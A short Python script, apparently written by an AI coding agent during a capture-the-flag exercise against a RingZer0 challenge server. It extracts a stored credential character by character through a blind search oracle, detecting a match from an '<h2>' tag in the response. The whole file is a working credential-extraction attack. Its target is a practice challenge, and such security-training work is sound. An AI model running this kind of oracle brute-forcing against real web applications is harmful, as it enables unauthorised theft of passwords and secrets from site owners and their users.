#!/usr/bin/env python3
import argparse
import re
import string
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10356/"
ALPHABET = string.ascii_uppercase + string.digits


def hit(row_id, field, pattern):
    data = {"search": "search", "user##id": str(row_id), field: pattern}
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-ctf-grow-credential/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=5) as r:
        text = r.read().decode("utf-8", errors="replace")
    return bool(re.search(r"<h2>", text))


def grow(row_id, field, prefix, max_len=32):
    cur = prefix
    print(f"start {field}={cur}", flush=True)
    while len(cur) < max_len:
        matches = []
        for ch in ALPHABET:
            pat = cur + ch
            try:
                if hit(row_id, field, pat):
                    matches.append(ch)
                    print(f"hit {pat}", flush=True)
            except Exception as e:
                print(f"err {pat}: {e}", flush=True)
            time.sleep(0.05)
        if not matches:
            print(f"stop no extension: {cur}", flush=True)
            return cur
        if len(matches) > 1:
            print(f"ambiguous from {cur}: {matches}", flush=True)
            return cur
        cur += matches[0]
    print(f"max_len reached: {cur}", flush=True)
    return cur


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("row_id", type=int)
    ap.add_argument("field")
    ap.add_argument("prefix")
    args = ap.parse_args()
    grow(args.row_id, args.field, args.prefix)


if __name__ == "__main__":
    main()
